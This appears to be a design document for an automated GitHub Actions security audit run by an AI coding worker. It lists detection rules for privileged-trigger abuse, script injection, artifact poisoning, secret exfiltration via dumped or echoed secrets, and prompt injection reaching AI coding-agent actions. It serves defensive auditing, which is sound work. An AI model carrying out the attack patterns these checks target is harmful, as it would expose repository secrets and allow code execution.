| `issues`                                                    | Runs with write tokens on issue-payload data an attacker can author.                                                                                                                                                                  |
| `discussion`, `discussion_comment`                          | Same risk profile as the issue triggers — attacker-authored payload reaches a privileged runner context.                                                                                                                              |
| `pull_request_review`, `pull_request_review_comment` (v10,) | Run with the same secrets + write `GITHUB_TOKEN` and carry an attacker-influenced review body (`github.event.review.body`).                                                                                                           |

What the two checks flag under this family:

- **#6 — Privileged trigger only when required.** A privileged-trigger workflow
  without a justification comment in the workflow header explaining why the
  privileged trigger is needed and which attacker-influenced inputs are
  explicitly not trusted is filed at **`severity:medium`**.
- **#10 — No third-party Actions or checkout-of-untrusted-ref on a privileged
  trigger.** Filed at **`severity:high`**:
  - Any third-party Action (not `actions/*` or `stSoftwareAU/*`) invoked from a
    privileged-trigger workflow.
  - Any `actions/checkout` (or equivalent) that checks out an
    attacker-controllable ref under a privileged trigger — e.g.
    `github.event.pull_request.head.ref`,
    `github.event.workflow_run.head_branch`/`.head_sha`, a comment body, or
    another PR-controlled value — without a justification comment and an
    explicit author/association guard
    (`github.event.issue.author_association == 'OWNER'`,
    `github.event.workflow_run.event == 'push'` with head=base, etc.).
  - Any `run:` step that executes content from such a ref (e.g. a script under
    the PR head) without the same guard.

The privileged-trigger family is tightly coupled to two other RCE classes:

- **Script injection (#22).** Every interpolation of an attacker-controllable
  `${{ github.* }}` field into a `run:` step under one of these triggers is a
  direct-RCE path. #22 catches it at `severity:high` regardless of trigger; the
  privileged-trigger family makes the privilege escalation explicit when the
  attacker also controls the ref or the action selection.
- **Artifact poisoning (#23 in v4,).** A privileged consumer that downloads an
  artifact produced by an unprivileged upstream run and then extracts, executes,
  or trusts its contents is the canonical `workflow_run` hazard. The check
  (filed at `severity:high`) requires both a download keyed on
  `github.event.workflow_run.id` (or another untrusted-run key) and a concrete
  consume-as-code line — extraction-and-run, source/eval,
  `$GITHUB_ENV`/`$GITHUB_PATH` write, or `actions/github-script` with artifact
  bytes — before filing. See the prompt's check #23 catalogue for the full
  pattern list and the quarantine-style suggested fix.

The **Deno-coordination** rule applies to the stale-action (#16) and EOL-runtime
(#17) checks: when the repo is a Deno repo (root holds any of `deno.json`,
`deno.jsonc`, or `deno.lock`) and the offending step is Node-specific, the
suggested fix leads with migrating to Deno tooling (`denoland/setup-deno` +
`deno run` / `deno test`) rather than blindly bumping the Node major; a straight
major bump is offered only as a fallback for genuinely Node-only repos.

## Idle trigger

```mermaid
sequenceDiagram
    autonumber
    participant Main as run_core (main loop)
    participant Filer as maybe-file-idle-task
    participant Template as github-actions-audit template
    participant Claude
    participant GH as GitHub

    Main->>Filer: idle pass — nothing claimable
    Filer->>Filer: per-repo wrapper census<br/>(which repos already hold one?)
    Filer->>Filer: 1/20 RNG picks github-actions-audit<br/>(uniform over the registered templates)
    Filer->>Template: buildIssueBody(repo)
    Template->>Template: load prompts/github_actions_audit/<br/>(substitute placeholders + catalogue tables)
    Template->>GH: gh issue create — title `Run a GitHub Actions audit`,<br/>label `idle-task`, no milestone
    GH-->>Filer: new human-style wrapper issue
    Main->>Main: next iteration claims the idle-task issue
    Main->>Template: idle_task_claim_handler.runTask(repo)
    Template->>GH: ensure `github-actions-audit` label exists
    Template->>GH: list open `github-actions-audit` issues (BEFORE snapshot)
    Template->>Template: actionlint-in-CI pre-check
    opt actionlint not invoked in CI
        Template->>GH: file BP-LINTER-github-actions (severity:high)
    end
    Template->>Template: runner-deprecation scan
    opt deprecation findings survive dedup
        Template->>GH: file BP-RUNNER-… issues (one per finding)
    end
    Template->>Template: native scanners (SHA-pin, permissions, script-injection, trigger, persist-credentials, artefact-upload, deploy-secret-environment, cloud-credential, milestone-filter, unattended-conformance)
    opt native findings survive dedup
        Template->>GH: file BP-SHA-PIN-… / BP-PERMISSIONS-… / BP-INJECTION-… / BP-TRIGGER-… / BP-PERSIST-CREDS-… / BP-ARTIFACT-UPLOAD-… / BP-SECRET-EXFIL-… / BP-DEPLOY-SECRET-ENV-… / BP-CLOUD-OIDC-… / BP-MILESTONE-FILTER-… / BP-GITLEAKS-… / BP-CI-INSTALL-PIN-… / BP-DEPENDENCY-AGE-… / BP-UNATTENDED-… issues
    end
    Template->>Claude: invoke with prompt<br/>(known-open ids = pre-filed + existing skip-list)
    Claude->>GH: gh issue create — one per surviving finding (cap 6)
    Claude-->>Template: clean exit (no JSON, no summary)
    Template->>GH: list open `github-actions-audit` issues (AFTER snapshot)
    Template->>Template: diff AFTER − BEFORE = newly-filed issue numbers
    Template-->>Main: close wrapper with "no findings" or<br/>"GitHub Actions audit complete. Filed N issues: …" or<br/>"Newly-filed count unavailable …" (a snapshot lookup failed)
```

The flowchart below summarises the same flow as a decision tree.

```mermaid
flowchart TD
    classDef gate fill:#fef3c7,stroke:#b45309,color:#1f2937;
    classDef phase fill:#dbeafe,stroke:#1d4ed8,color:#1f2937;
    classDef output fill:#dcfce7,stroke:#15803d,color:#1f2937;

    Idle[Idle trigger<br/>run_core: nothing claimable]
    Idle --> Pick{1/20 RNG over the<br/>registered idle-task templates}
    Pick -- github-actions-audit --> FileWrapper[File wrapper issue<br/>title: 'Run a GitHub Actions audit'<br/>label: idle-task<br/>no milestone — skipMilestone: true]:::output
    FileWrapper --> Claim[Next iteration<br/>claims the idle-task issue]
    Claim --> Ensure[Ensure `github-actions-audit` label exists]:::phase
    Ensure --> Before[Snapshot 1 — list open<br/>`github-actions-audit` issues BEFORE]:::phase
    Before --> Lint{actionlint invoked in CI?}
    class Pick,Lint gate;
    Lint -- yes --> Runner
    Lint -- no --> FileLinter[File BP-LINTER-github-actions<br/>severity:high — counts to 6-cap]:::output
    FileLinter --> Runner[Runner-deprecation scan]:::phase
    Runner --> PreRunner[File surviving BP-RUNNER-… findings<br/>one issue each]:::output
    PreRunner --> Native[Native scanners:<br/>SHA-pin, permissions, script-injection, trigger,<br/>persist-credentials, artefact-upload, deploy-secret-environment,<br/>cloud-credential, milestone-filter,<br/>gitleaks-drift, gitleaks-PR-coverage,<br/>unattended-conformance]:::phase
    Native --> PreNative[File surviving BP-SHA-PIN-… /<br/>BP-PERMISSIONS-… / BP-INJECTION-… / BP-TRIGGER-… /<br/>BP-PERSIST-CREDS-… / BP-ARTIFACT-UPLOAD-… /<br/>BP-SECRET-EXFIL-… / BP-DEPLOY-SECRET-ENV-… /<br/>BP-CLOUD-OIDC-… / BP-MILESTONE-FILTER-… / BP-GITLEAKS-… /<br/>BP-CI-INSTALL-PIN-… / BP-DEPENDENCY-AGE-… /<br/>BP-UNATTENDED-… findings]:::output
    PreNative --> Run[Invoke Claude<br/>read-only static review<br/>known-open = pre-filed + existing]:::phase
    Run --> Cap[Triage — drop unbacked,<br/>dedup, suppress, cap at 6<br/>high > medium > low]:::phase
    Cap --> FileFindings[Phase 4 — gh issue create<br/>labels: github-actions-audit, severity:&lt;level&gt;]:::phase
    FileFindings --> After[Snapshot 2 — list open<br/>`github-actions-audit` issues AFTER]:::phase
    After --> Diff[Template diff:<br/>AFTER − BEFORE = newly filed]:::output
    Diff --> Close[Close wrapper with summary<br/>'no findings' OR<br/>'GitHub Actions audit complete. Filed N issues: …' OR<br/>'Newly-filed count unavailable …'<br/>never raises a PR]:::output
```

## Wrapper issue layout

The wrapper issue is **human-style** — no hidden marker, no parameters block.
Anyone can paste the same prompt into a fresh issue with the `idle-task` label
and the worker will run it identically.

- **Title:** the literal string `Run a GitHub Actions audit`. Dispatch matches
  the title to
  [`githubActionsAuditTemplate.buildIssueTitle(repo)`](../worker/deno/lib/idle_task_templates/github_actions_audit_template.ts).
- **Body:** the latest `prompts/github_actions_audit/` template with the five
  placeholders substituted at file time — `{{SUPPRESSED_IDS}}`,
  `{{KNOWN_OPEN_FINDING_IDS}}` and `{{OPEN_ISSUE_TITLES}}` (all render as
  `(none)` on the wrapper itself; both dedup lists are rebuilt from live issues
  and the pre-filers at claim time, **repo-wide and label-blind** — see
  [Cross-label dedup](IDLE-TASK-FRAMEWORK.md#cross-label-dedup--the-open-issue-title-list)
  for the bounds, the loud `TRUNCATED` log, and the silent-skip rule), plus the
  `{{ACTIONS_CATALOGUE_TABLE}}` and `{{EOL_RUNTIMES_TABLE}}` reference tables
  rendered from the foundation catalogue.
- **Body fingerprint:** the prompt's H1 begins `# GitHub Actions
  Audit …`,
  matched by `GITHUB_ACTIONS_AUDIT_BODY_FINGERPRINT` so dispatch recognises the
  wrapper even if the title was edited (body-fingerprint dispatch).
- **Label:** the canonical `idle-task` label. No workflow labels.
- **No milestone** — the template sets `skipMilestone: true`, so the wrapper
  never gates a milestone-merge PR.

## Cadence — once per week per repo

The template sets `cooldownHours: 168`, so a given repo's workflows are audited
**at most once per week**. The per-repo cooldown gate
(`worker/deno/lib/idle_task_cooldown_gate.ts`) keys the window off the
`createdAt` of the most recent wrapper or finding the template produced in that
repo, so a fast-failing scan still counts towards the window. A weekly sweep
deliberately runs less often than the framework default (24h) — workflows change
far less often than application code.

## Issue label scheme

Filed GitHub Actions audit issues carry exactly two labels — no
operational/workflow label is ever added.

| Label                  | Allowed values                                     | Meaning                                                                                                                                                                                                                           |
| ---------------------- | -------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `github-actions-audit` | (constant)                                         | Always present; used by the before/after snapshot query. The finding-id dedup and known-open look-ups are repo-wide (Issue #539) and do not filter on it. The template seeds the label on first use (it is not seeded elsewhere). |
| `severity:<level>`     | `severity:high`, `severity:medium`, `severity:low` | Exactly one per issue.                                                                                                                                                                                                            |

Unlike the best-practices scan there is **no `lang:<bucket>` label** — the scan
is single-scope, so a single `github-actions-audit` label scopes all findings.

Operational labels (`planning`, `work-on`, `top-priority`, `low-priority`,
`failed`, `failed-once`, `needs-human`, `best-model`, `question`,
`refine-issue`) are **never** applied by the scanner. The canonical
pickup-priority order is `top-priority` > `work-on` > `low-priority` >
`idle-task`; `idle-task` is the only label the Vibe Coder may self-apply.
[`label_security.ts`](../worker/deno/lib/label_security.ts) strips any
operational label added by the worker on the next scan, so an accidental
operational label cannot persist.

### Severity guidance

- **`severity:high`** — active supply-chain or privilege-escalation risk
  (unpinned third-party action, checkout or execution of an
  attacker-controllable ref/input under a **privileged trigger** —
  `pull_request_target`, `workflow_run`, `issue_comment`, `issues`,
  `discussion`, `discussion_comment`, `pull_request_review`,
  `pull_request_review_comment` — without an author/association guard,
  third-party Action invoked under a privileged trigger, org-wide secret exposed
  to PR-controlled code, `id-token: write` granted too broadly, missing
  actionlint CI gate, **PWN-request** — a privileged trigger builds/executes the
  untrusted PR head with secrets in scope (#26), **secret exfiltration** — a
  `toJson(secrets)` dump or a secret echoed into logs/output/artifacts (#27),
  and an **AI coding action** invoked with a secret-leaking debug flag or under
  an untrusted trigger with write scope (#29), and a **deploy job reading a
  secret outside the default-branch-only Environment** or an unfiltered
  `on: push` in a workflow that reads a secret (#42)).
- **`severity:medium`** — a hardening gap that is not directly exploitable but
  weakens the posture (missing `permissions:` block, missing `timeout-minutes`,
  EOL runtime, stale action major, missing concurrency on a pile-up-prone
  workflow, a privileged trigger declared without a justification comment,
  **action cache poisoning** — a cache write reachable from a fork or privileged
  trigger (#28), a limited-exposure **AI coding action** hardening gap (#29),
  a **cost and speed** finding (#37–#41) with a measured saving of at least
  30 min/week, and each native unattended-conformance finding).
- **`severity:low`** — advisory hygiene (duplicate logical check, obsolete ref,
  deprecated action, copy-paste block, a cost and speed finding saving less or
  `unmeasured`) that does not block merges.

## Stable finding ID recipe

For the **base** checks (#1–#8), the **supply-chain** checks (#9–#15), the
**script-injection** check (#22), the **artifact-poisoning** check (#23 in v4,),
the **checkout-persist-credentials** check (#23 in the v3 prompt slot, ), the
**`secrets: inherit`** check (#24,), the **container-image pinning** check
(#25,), the **PWN-request** check (#26,), the **secret-exfiltration** check
(#27,), the **cache-poisoning** check (#28,), and the **AI-coding-action** check
(#29,), the stable id is `BP-<12 hex>` computed from the inputs:

```
{ repo, "github-actions-audit", slug-of-title, primary file }
```

The literal `"github-actions-audit"` discriminator is **required** so these ids
never collide with best-practices findings for the same file/title — both
families share the `BP-` id space, but the discriminator keeps them disjoint
(mirrors the test-audit pattern). `slug-of-title` is the finding title
lower-cased with non-alphanumeric runs replaced by `-`. Whitespace and
identifier renames are normalised to equivalence so the same root cause yields
the same id across runs.

The remaining checks keep **specific-prefix** id shapes for dedup
back-compatibility with findings filed by the retired best-practices
`github-actions` bucket:

| Prefix                               | Check                                | Derivation                                                                                                                                                                                              |
| ------------------------------------ | ------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `BP-STALE-ACTION-<owner>-<action>`   | #16 stale major                      | `<owner>/<action>` with the slash replaced by `-`, lower-cased.                                                                                                                                         |
| `BP-EOL-RUNTIME-<runtime>-<version>` | #17 EOL runtime                      | `<runtime>` ∈ `node`/`python`/`java`/`go`; `<version>` is the declared version string.                                                                                                                  |
| `BP-OBSOLETE-STEP-<owner>-<action>`  | #18 deprecated action                | `<owner>/<action>` slash → hyphen, lower-cased.                                                                                                                                                         |
| `BP-DUP-IN-FILE-<12 hex>`            | #19 in-file duplicate                | hash of `(workflow path, duplicate signal, sorted job/step coordinates)`.                                                                                                                               |
| `BP-DUP-XFILE-<12 hex>`              | #20 cross-file duplicate             | hash of `(duplicate signal, sorted workflow paths)`.                                                                                                                                                    |
| `BP-OBSOLETE-REF-<12 hex>`           | #21 obsolete ref                     | hash of `(workflow path, dead reference, job/step coordinates)`.                                                                                                                                        |
| `BP-CONTAINER-PIN-<image-slug>`      | #35 untrackable container pin (v17)  | The image path (registry host included when written out) lower-cased with non-alphanumeric runs collapsed to a single hyphen — e.g. `BP-CONTAINER-PIN-semgrep-semgrep`. One finding per image per repo. |
| `BP-CONTAINER-STALE-<image-slug>`    | #36 stale container digest (v17)     | Same slug shape as #35 — e.g. `BP-CONTAINER-STALE-semgrep-semgrep`. One finding per image per repo.                                                                                                     |
| `BP-CI-COST-<check>-<12 hex>`        | #37–#41 cost and speed (Issue #2578) | hash of `(check, sorted workflow paths)`.                                                                                                                                                               |

Further prefixes are produced by the template's pre-filers (below), not by
Claude:

- `BP-LINTER-github-actions` — the actionlint-in-CI pre-check. The shape is
  shared with the retired best-practices `github-actions` bucket so dedup
  against findings filed by the old path continues to work.
- `BP-RUNNER-<action-slug>-<reason-slug>` — the runner-deprecation pre-filer
  (e.g. `BP-RUNNER-actions-checkout-node20`).
- `BP-SHA-PIN-<owner>-<action-slug>` — the native SHA-pin pre-filer (e.g.
  `BP-SHA-PIN-actions-checkout`, or
  `BP-SHA-PIN-org-repo-github-workflows-build-yml` for a cross-repo
  reusable-workflow call). The `<action-slug>` is the remainder of the `uses:`
  path with non-alphanumeric runs collapsed to a single hyphen, lower-cased.
- `BP-ACTIONS-LOCK-STALE-<slug>` — the native workflow-lockfile pre-filer
  (Issue #5051), one per workflow whose tag ref has no matching entry or
  dependency record in `.github/workflows/actions.lock`. `<slug>` is the
  workflow path below `.github/workflows/` (extension included), lower-cased
  with non-alphanumeric runs collapsed to a single hyphen (e.g.
  `BP-ACTIONS-LOCK-STALE-ci-yml` for `ci.yml`).
- `BP-ACTIONS-LOCK-INVALID` — the same pre-filer's finding for a present but
  invalid or unsupported `.github/workflows/actions.lock`. One id per
  repository.
- `BP-PERMISSIONS-<workflow-basename>[-<job>]` — the native permissions
  pre-filer (e.g. `BP-PERMISSIONS-ci` for a top-level `write-all`, or
  `BP-PERMISSIONS-ci-build` for a job with no `permissions:` block). The
  `<workflow-basename>` is the workflow filename without its directory or
  extension; the optional `<job>` suffix is the job name. Both are lower-cased
  with non-alphanumeric runs collapsed to a single hyphen.
- `BP-INJECTION-<workflow-basename>-<job>-<step-index>` — the native
  script-injection pre-filer (e.g. `BP-INJECTION-ci-build-0` for the first
  `run:` step of the `build` job in `ci.yml`). The `<step-index>` is the 0-based
  position of the step within the job's `steps` array; the `<workflow-basename>`
  and `<job>` are lower-cased with non-alphanumeric runs collapsed to a single
  hyphen.
- `BP-AI-INJECTION-<workflow-basename>-<job>-<step-index>` — the native
  AI-action prompt-injection pre-filer (check #31, GitLost,; e.g.
  `BP-AI-INJECTION-agent-triage-0` for the first agent step of the `triage` job
  in `agent.yml`). Same slug/step-index shape as `BP-INJECTION-…`, but fires on
  an untrusted `${{ github.event.* }}` field reaching an **AI coding-agent
  action**'s `with:` inputs rather than a `run:` shell — produced by the same
  `run_injection_scanner.ts` module.
- `BP-TRIGGER-<workflow-basename>` — the native workflow-trigger pre-filer (e.g.
  `BP-TRIGGER-ci` for `ci.yml`). The `<workflow-basename>` is the workflow
  filename without its directory or extension, lower-cased with non-alphanumeric
  runs collapsed to a single hyphen.
- `BP-PERSIST-CREDS-<workflow-basename>` — the native
  checkout-persist-credentials pre-filer (e.g. `BP-PERSIST-CREDS-ci` for
  `ci.yml`). **One finding per workflow file**, not per checkout step (Issue
  #2221): every offending step in the file is listed in the one finding's body,
  because the fix for all of them is the same edit to the same file. The
  `<workflow-basename>` is the workflow filename without its directory or
  extension, lower-cased with non-alphanumeric runs collapsed to a single
  hyphen.
- `BP-ARTIFACT-UPLOAD-<workflow-basename>` — the native broad-artefact-upload
  pre-filer (e.g. `BP-ARTIFACT-UPLOAD-ci` for `ci.yml`). **One finding per
  workflow file**, on the same Issue #2221 reshape and for the same reason — the
  per-step shape files N issues for one file whose N offenders take one edit to
  fix.
- `BP-SECRET-EXFIL-<workflow-basename>` — the native secret-exfiltration
  pre-filer (check 27, e.g. `BP-SECRET-EXFIL-ci` for `ci.yml`). **One finding
  per workflow file**, `severity:high`.
- `BP-DEPLOY-SECRET-ENV-<workflow-basename>` — the native
  deploy-secret-environment pre-filer (e.g. `BP-DEPLOY-SECRET-ENV-release` for
  `release.yml`). **One finding per workflow file**; per-job (`…-<job>`) and
  `…-push` ids are used for dedup.
- `BP-CLOUD-OIDC-<workflow-basename>` — the native cloud-credential pre-filer
  (check 11). **One finding per workflow file**, `severity:medium`; per-job
  (`…-<job>`) and `…-workflow-env` ids are used for dedup.
- `BP-MILESTONE-FILTER-<workflow-basename>` — the native milestone-branch-filter
  pre-filer (e.g. `BP-MILESTONE-FILTER-validate` for `validate-scripts.yml`).
  The `<workflow-basename>` is lower-cased with non-alphanumeric runs collapsed
  to a single hyphen.
- `BP-GITLEAKS-<CLASS>-<workflow-basename>` — the native gitleaks-drift
  pre-filer, where `<CLASS>` is `BRANCH`, `ACTION-STALE`, `NO-FALLBACK`, or
  `NO-PR-TRIGGER` (e.g. `BP-GITLEAKS-ACTION-STALE-gitleaks` for `gitleaks.yml`).
  The `<workflow-basename>` is lower-cased with non-alphanumeric runs collapsed
  to a single hyphen.
- `BP-SEMGREP-TOKEN-CONFIG-<workflow-basename>` — the native semgrep-token drift
  pre-filer (Issue #4341): a workflow that passes `SEMGREP_APP_TOKEN` to
  `semgrep ci --config`, which `semgrep ci` rejects as fatal. Reported by
  [`semgrep_token_drift_scanner.ts`](../worker/deno/lib/semgrep_token_drift_scanner.ts);
  no network.
- `BP-NODE-RUNTIME-<workflow-basename>-<job>-<step-index>` and
  `BP-NODE-RUNTIME-<workflow-basename>-UNPARSEABLE` — the native Node-runtime pin
  pre-filer (Issue #6015): an `actions/setup-node` step whose `node-version` is
  a floating alias, an unsupported line, a release below its line's patched
  floor, an unverifiable value or absent. A `${{ matrix.<key> }}` reference is
  resolved to the matrix's literal values (including `include:` entries) and
  each value is checked; any other expression or a matrix it cannot read is
  reported as unverifiable. The audit reads a plain `node-version-file` from the
  checkout through the confined reader and judges its single exact release like
  `node-version`: a patched file files nothing, and a missing, refused (for
  example a symlink resolving outside the checkout) or non-plain file is a
  finding. The file-scoped `node-runtime-pins` check, which cannot read the
  checkout, reports a `node-version-file` as unverifiable. `<job>` is `runs`
  for a composite action; the
  `UNPARSEABLE` id covers a file that mentions `setup-node` but did not parse.
  `severity:high`. Reported by
  [`node_runtime_pin_scanner.ts`](../worker/deno/lib/node_runtime_pin_scanner.ts),
  with the floors owned by
  [`node_runtime_policy.ts`](../worker/deno/lib/node_runtime_policy.ts); no
  network.
- `BP-GITLEAKS-NOT-OBSERVED` — the native gitleaks PR-coverage pre-filer (Issue
  #601). One id per repository, not per workflow: the claim is about the repo's
  observed pull-request coverage, not about a particular file.
- `BP-CI-INSTALL-PIN-<tool>-<package-slug>` — the native unpinned-CI-install
  pre-filer (e.g. `BP-CI-INSTALL-PIN-gem-bundler-audit`,
  `BP-CI-INSTALL-PIN-npm-markdownlint-cli2`, `BP-CI-INSTALL-PIN-cargo-<crate>`).
  `<tool>` is `npm`, `npx`, `gem`, or `cargo`; `<package-slug>` is the package
  name lower-cased with non-alphanumeric runs collapsed to a single hyphen. That
  collapse is lossy — `@foo/bar`, `foo.bar` and `foo_bar` all slug to `foo-bar`
  — so a name that does not round-trip through the slug carries a
  12-hex-character digest of the raw name (`@scope/tool` →
  `scope-tool-9ff9b400e96c`), and a punctuation-only name that slugs to nothing
  becomes `pkg-<digest>`. A name already in `[a-z0-9-]` form keeps its plain
  slug, so ids such as `BP-CI-INSTALL-PIN-npm-markdownlint-cli2` are unchanged.
  Without the digest one suppression silently waived every package sharing the
  slug. One id per package coordinate, however many call-sites it has. For cargo
  git or path installs without a named crate, the source URL or path is the
  coordinate and uses the same slug and digest rule.

- `BP-UNATTENDED-<CAPABILITY>-<path-slug>` — the native unattended-conformance
  pre-filer (Issue #6567), where `<CAPABILITY>` is `TRIGGER`, `APPROVAL`,
  `RIGHTS`, `SEPARATION` or `CREDENTIALS` and the slug is the path below
  `.github/`. One finding per file and capability; per-job ids (`…-<job>`,
  `…-workflow`) are honoured for dedup and suppression.
- `BP-DEPENDENCY-AGE-<workflow-path-slug>` — explicit native Deno zero-age
  overrides, using the install scanner's injective slug/digest rule. One id per
  file consolidates its affected steps; the workflow gate checks individual
  step identities as well.

The `BP-PERSIST-CREDS-…` and `BP-ARTIFACT-UPLOAD-…` families carried a per-step
`BP-…-<workflow-basename>-<job>-<step-index>` id before Issue #2221. Those
per-step ids are never filed as issues again, but they are still **honoured**: a
repository that already has an open per-step issue for a file yields no per-file
finding for it, an in-source `best-practice-ignore` marker written against one
still suppresses its step, and the pre-PR changed-workflow gate
([`workflow_file_checks.ts`](../worker/deno/lib/workflow_file_checks.ts))
reports per step so a step a branch **adds** is never masked by a pre-existing
one. The reshape therefore never re-files against a repository mid-flight.

## Pre-filers

The pre-filers run in the Deno template **before** Claude runs, so they land
first and their ids are added to the known-open list passed to the prompt
(Claude does not re-emit them). A failure of the native pre-filer block, the
actionlint-in-CI, settings or worker-token steps, an unreadable lockfile, a
failed advisory, allowed-actions or token-privilege lookup, or an unresolved
default branch, is named in the close summary as a skipped check. They are wired
in
[`github_actions_audit_template.ts`](../worker/deno/lib/idle_task_templates/github_actions_audit_template.ts).

### Actionlint-in-CI pre-check

This is a **configuration audit**, not a linter invocation — the same shape as
the linter-in-CI section in
[`docs/BEST-PRACTICES-SCAN.md`](BEST-PRACTICES-SCAN.md#ci-gate-check-linter--compile).
The check walks `.github/workflows/*.yml`/`*.yaml`, parses each workflow with
`@std/yaml`, and inspects every `step.run` and `step.uses` string for an
`actionlint` invocation. It does **not** run actionlint.

| Expected linter                           | Triggers a finding when…         | Stable id                  | Severity        |
| ----------------------------------------- | -------------------------------- | -------------------------- | --------------- |
| `actionlint` invoked from a workflow step | No workflow invokes `actionlint` | `BP-LINTER-github-actions` | `severity:high` |

When the gate is missing, the template files a pre-rendered `severity:high`
issue tagged `github-actions-audit` + `severity:high`. The pre-filed id retains
the `BP-LINTER-github-actions` shape used by the daily best-practices
`github-actions` bucket so dedup with findings filed by the old path continues
to work. The finding **counts against the 6-issue cap** — it consumes the first
slot and leaves five for Claude. The check is implemented via
[`linter_in_ci_check.ts`](../worker/deno/lib/linter_in_ci_check.ts), hard-wired
to the `github-actions` bucket.

### Runner-deprecation pre-filer

The runner-deprecation scanner
([`runner_deprecation_scanner.ts`](../worker/deno/lib/runner_deprecation_scanner.ts))
queries recent workflow runs for GitHub's "Node.js NN actions are deprecated" /
`set-output` / `save-state` runner warnings and turns each into a
`BP-RUNNER-<action-slug>-<reason-slug>` finding. Each surviving finding
(deduplicated against the existing known-open ids and the actionlint pre-file)
becomes its own `github-actions-audit` issue via the shared filer
([`runner_deprecation_filer.ts`](../worker/deno/lib/runner_deprecation_filer.ts),
called with `scanLabel: github-actions-audit` and no `lang:*` label). If the
scanner throws, the error is captured in the wrapper close-comment and the run
continues — a transient scan hiccup never aborts the audit.

### Native SHA-pin pre-filer

The SHA-pin scanner
([`action_pin_scanner.ts`](../worker/deno/lib/action_pin_scanner.ts))
deterministically flags third-party `uses:` — both actions and cross-repo
reusable-workflow calls (`owner/repo/.github/workflows/x.yml@<ref>`) — whose ref
after `@` is **not** a full 40-character commit SHA (`/^[0-9a-f]{40}$/`), unless
a valid, current workflow lockfile covers it (see below). It reads the repo's
workflow and composite-action files via `readWorkflowFiles`
([`workflow_scan_common.ts`](../worker/deno/lib/workflow_scan_common.ts)) and
inspects each `uses:` line — no network, no `gh` API. It also reads
`.github/workflows/actions.lock` from the same checkout (the revision the
workflows were read from) through
[`actions_lockfile.ts`](../worker/deno/lib/actions_lockfile.ts), which validates
the lockfile. The audit template runs both as step 5b.

**Workflow lockfile.** A repo that adopts GitHub's workflow dependency lockfile
commits `.github/workflows/actions.lock`, generated and verified with
`gh actions-lock` (see [REFERENCES.md](REFERENCES.md)). A tag ref is compliant
only when its workflow is listed under the lockfile's `workflows:` key
(onboarded), its `owner/repo@ref` pin appears in that workflow's list, and the
lockfile holds a dependency record for it. Lockfiles never exempt a
reusable-workflow call at `jobs.<id>.uses`, which `gh actions-lock` does not
lock, and local `./` actions are never followed or locked.

Carve-outs (mirroring v7 prompt checks #1 and #13, and the lockfile rules above):

| `uses:` shape                                                                | Flagged?                                                                      |
| ---------------------------------------------------------------------------- | ----------------------------------------------------------------------------- |
| `actions/checkout@<40-hex SHA>`                                              | No — already correct                                                          |
| `actions/checkout@v4` / `@main`, no lockfile                                 | **Yes** — mutable tag/branch                                                  |
| `actions/checkout@v4` in a workflow not listed in the lockfile               | **Yes** — partial adoption keeps the SHA rule                                 |
| `actions/checkout@v4` in an onboarded workflow, with matching entry and record | No — locked tag ref in a valid lockfile                                    |
| `actions/checkout@v4` in an onboarded workflow, without a matching entry or record | No SHA-pin finding — **`BP-ACTIONS-LOCK-STALE-<slug>`** instead (one per workflow) |
| `actions/checkout@v4` while the lockfile is present but invalid              | **Yes** — falls back to the SHA rule, plus `BP-ACTIONS-LOCK-INVALID`          |
| `stSoftwareAU/*@v1`                                                          | No — first-party may pin to a tag                                             |
| `./.github/actions/setup`                                                    | No — local same-repo reference                                                |
| `owner/repo/.github/workflows/x.yml@v1`                                      | **Yes** — cross-repo reusable workflow; a lockfile never covers it            |
| `docker://image:tag`                                                         | No — container digest pinning is the LLM's job (v7 #25)                       |

Composite-action files under `.github/actions/` are not onboarded and keep the
SHA rule even when the lockfile lists a workflow that calls them.

Findings **consolidate one per distinct unpinned coordinate** (the `uses:` value
without `@ref`), with the body's `## Evidence` block listing every call-site
`file:line` — mirroring v7 #16 "one finding per action per repo" to avoid issue
floods. Each is filed at `severity:high` (an unpinned third-party action sits in
the v7 high band) via the shared `fileWorkflowFinding` helper, deduplicated
against the existing known-open ids plus the actionlint and runner pre-files. An
in-source `best-practice-ignore: BP-SHA-PIN-…` marker on (or immediately above)
a call-site suppresses that call-site; a coordinate with no surviving call-sites
yields no finding. A scanner failure is swallowed so it never aborts the audit.

**Lockfile findings.** A tag ref in an onboarded workflow with no matching
entry or dependency record (a newly added action, a ref mismatch, or a missing
record) yields one `BP-ACTIONS-LOCK-STALE-<slug>` finding per workflow, where
the slug is taken from the path below `.github/workflows/`. It is filed at
`severity:high`, and its fix is to re-run `gh actions-lock`, keep the tags
rather than rewriting them to SHAs, and add `gh actions-lock --verify` to CI. A
present but invalid or unsupported lockfile (bad YAML, an unknown or unsupported
`version` including v0.0.1, missing or invalid fields, a bad commit digest,
non-positive ids, a `uses:` naming a missing dependency, or unknown keys) yields
one `BP-ACTIONS-LOCK-INVALID` finding at `severity:high` quoting the reason. Its
tag refs then fall back to `BP-SHA-PIN-…` as if no lockfile existed, because
unverifiable evidence is not proof.

**Unreadable lockfile.** If `.github/workflows/actions.lock` exists but cannot be
read (any read error other than not-found), the SHA-pin and lockfile pre-filers
are skipped for that run with a logged warning and named as a skipped check.
That is an unknown, retryable result, as in Issue #5009; the other pre-filers
still run.

The v7 prompt SHA-pin checks (#1/#13/#25) are **retained** — they keep the
judgement-heavy long tail (container `@sha256:` digests,
provenance-as-sole-gate). Check #1 now accepts an action dependency covered by a
valid, current lockfile, and check #13 states that a lockfile never covers a
reusable-workflow call. The native and LLM paths agree on severity, and the
pre-filed ids in the known-open list stop Claude double-filing the unambiguous
cases.

The PR-time `action-pins` check in
[`workflow_file_checks.ts`](../worker/deno/lib/workflow_file_checks.ts) stays
SHA-only and does not credit lockfile coverage. It holds the worker's own
workflow edits to the SHA-pin rule, which a repository that adopts the lockfile
also accepts.

### Native permissions pre-filer

The permissions scanner
([`workflow_permissions_scanner.ts`](../worker/deno/lib/workflow_permissions_scanner.ts))
deterministically flags the **decidable core** of v7 prompt check #2
(least-privilege `permissions:`). It reads the repo's workflow files via
`readWorkflowFiles`
([`workflow_scan_common.ts`](../worker/deno/lib/workflow_scan_common.ts)) and
inspects each parsed workflow's structure — no network, no `gh` API. Composite
actions and unparseable workflows are skipped.

| `permissions:` shape                                     | Flagged?                                                                     |
| -------------------------------------------------------- | ---------------------------------------------------------------------------- |
| No top-level block **and** a job with no job-level block | **Yes** — that job inherits the broad repository default (`severity:medium`) |
